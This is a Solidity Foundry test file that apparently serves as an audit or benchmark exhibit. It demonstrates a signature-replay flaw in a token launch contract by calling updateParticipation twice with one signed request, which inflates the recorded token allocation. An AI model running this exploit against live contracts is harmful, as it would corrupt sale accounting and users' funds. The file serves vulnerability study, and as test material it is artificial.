// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_212_L03_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA11CE);
    bytes32 internal constant USER_ID = keccak256("attacker-user");
    bytes32 internal constant PART_ID = keccak256("part-1");
    bytes32 internal constant NEW_PART_ID = keccak256("part-2");
    uint256 internal constant TOKEN_AMOUNT = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _victim(ATTACKER);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _fundAttacker();
        _participate();
        _replayEqualUpdate();
    }

    function _fundAttacker() private {
        vm.prank(admin.addr);
        currency.transfer(ATTACKER, 2000 * 10 ** launch.tokenDecimals());
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: ATTACKER,
            tokenAmount: TOKEN_AMOUNT,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(ATTACKER);
        currency.approve(address(launch), 2000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _replayEqualUpdate() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART_ID,
            newLaunchParticipationId: NEW_PART_ID,
            userId: USER_ID,
            userAddress: ATTACKER,
            tokenAmount: TOKEN_AMOUNT,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        uint256 balBefore = currency.balanceOf(ATTACKER);

        vm.startPrank(ATTACKER);
        launch.updateParticipation(req, sig);
        uint256 balAfterFirst = currency.balanceOf(ATTACKER);
        launch.updateParticipation(req, sig);
        uint256 balAfterSecond = currency.balanceOf(ATTACKER);
        vm.stopPrank();

        assertEq(balAfterFirst, balBefore, "equal update should not transfer");
        assertEq(balBefore - balAfterSecond, TOKEN_AMOUNT, "replay drained extra currency");

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_PART_ID);
        assertEq(info.currencyAmount, TOKEN_AMOUNT, "recorded only one payment");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID),
            2 * TOKEN_AMOUNT,
            "user token accounting inflated"
        );
    }
}
